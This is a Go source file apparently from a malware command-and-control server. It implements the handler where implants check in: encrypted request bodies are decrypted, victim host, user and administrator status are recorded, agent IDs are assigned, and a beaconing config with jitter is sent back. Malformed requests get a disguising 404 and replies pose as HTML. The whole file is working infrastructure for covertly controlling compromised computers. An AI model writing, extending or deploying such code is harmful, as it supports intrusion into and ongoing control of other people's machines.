package handles

import (
	"encoding/json"
	"fmt"
	"io"
	"log"
	"net/http"

	"github.com/google/uuid"

	"server/crypto"
	"server/db"
)

func extractInfo(data map[string]interface{}) map[string]interface{} {
	info := make(map[string]interface{})

	if v, ok := data["ComputerName"]; ok && v != nil {
		info["host"] = v
	}
	if v, ok := data["UserName"]; ok && v != nil {
		info["user"] = v
	}
	if v, ok := data["IsAdministrator"]; ok && v != nil {
		if b, ok := v.(bool); ok && b {
			info["admin"] = 1
		} else {
			info["admin"] = 0
		}
	}
	if v, ok := data["version"]; ok && v != nil {
		info["version"] = v
	}

	if nested, ok := data["info"].(map[string]interface{}); ok {
		if v, ok := nested["host"]; ok {
			info["host"] = v
		}
		if v, ok := nested["user"]; ok {
			info["user"] = v
		}
		if v, ok := nested["admin"]; ok {
			info["admin"] = v
		}
		if v, ok := nested["version"]; ok {
			info["version"] = v
		}
	}

	return info
}

// TODO: разделить логи на отдельные функции
func HandleRegister(w http.ResponseWriter, r *http.Request) {
	ip := r.RemoteAddr
	if forwarded := r.Header.Get("X-Forwarded-For"); forwarded != "" {
		ip = forwarded
	}

	log.Printf("[REG] incoming connect from=%s method=%s path=%s ua=%q body_len=%d",
		ip, r.Method, r.URL.Path, r.UserAgent(), r.ContentLength)

	if r.Method != http.MethodPost {
		log.Printf("[REG] <- %s: 404 (method not POST: %s)", ip, r.Method)
		http.NotFound(w, r)
		return
	}

	body, err := io.ReadAll(r.Body)
	if err != nil {
		log.Printf("[REG] <- %s: 404 (read body error: %v)", ip, err)
		http.NotFound(w, r)
		return
	}
	log.Printf("[REG] read body from=%s bytes=%d", ip, len(body))

	raw, err := crypto.DecryptBody(string(body))
	if err != nil {
		log.Printf("[REG] decrypt failed from=%s err=%v -> returning 404", ip, err)
		http.NotFound(w, r)
		return
	}

	var data map[string]interface{}
	if uErr := json.Unmarshal(raw, &data); uErr != nil {
		log.Printf("[REG] json unmarshal failed from=%s err=%v raw_len=%d -> returning 404", ip, uErr, len(raw))
		http.NotFound(w, r)
		return
	}

	if action, _ := data["action"].(string); action != "register" {
		log.Printf("[!] register: bad action from %s: %v -> returning 404", ip, data["action"])
		http.NotFound(w, r)
		return
	}

	agentID, _ := data["id"].(string)
	log.Printf("[REG] parsed action=%q id=%q from=%s", data["action"], agentID, ip)

	if agentID == "" {
		agentID = uuid.NewString()
		db.AgentCreate(agentID, map[string]interface{}{}, ip)
		log.Printf("[+] New agent (generated): %s from %s", agentID, ip)
	} else if !db.AgentExists(agentID) {
		db.AgentCreate(agentID, map[string]interface{}{}, ip)
		log.Printf("[+] New agent (from agent): %s from %s", agentID, ip)
	} else {
		log.Printf("[*] Reconnected: %s from %s", agentID, ip)
	}

	infoData := extractInfo(data)
	if len(infoData) > 0 {
		db.AgentUpdateInfo(agentID, infoData, ip)
		log.Printf("[*] info: host=%v user=%v admin=%v ver=%v",
			infoData["host"], infoData["user"], infoData["admin"], infoData["version"])
	} else {
		log.Printf("[!] info empty — agent didn't send system data")
	}

	resp := map[string]interface{}{
		"status": "ok",
		"id":     agentID,
		"config": map[string]interface{}{
			"beacon_interval_ms": 60000,
			"jitter_percent":     20,
		},
	}

	jsonBytes, mErr := json.Marshal(resp)
	if mErr != nil {
		log.Printf("[REG] <- %s (id=%s): 500 (json marshal error: %v)", ip, agentID, mErr)
		http.Error(w, "internal error", http.StatusInternalServerError)
		return
	}

	encoded, encErr := crypto.EncryptBody(jsonBytes)
	if encErr != nil {
		log.Printf("[REG] <- %s (id=%s): 500 (encrypt error: %v)", ip, agentID, encErr)
		http.Error(w, "internal error", http.StatusInternalServerError)
		return
	}

	w.Header().Set("Content-Type", "text/html")
	log.Printf("[REG] <- %s (id=%s): 200 plain_json=%s b64_len=%d",
		ip, agentID, string(jsonBytes), len(encoded))
	fmt.Fprint(w, encoded)
}
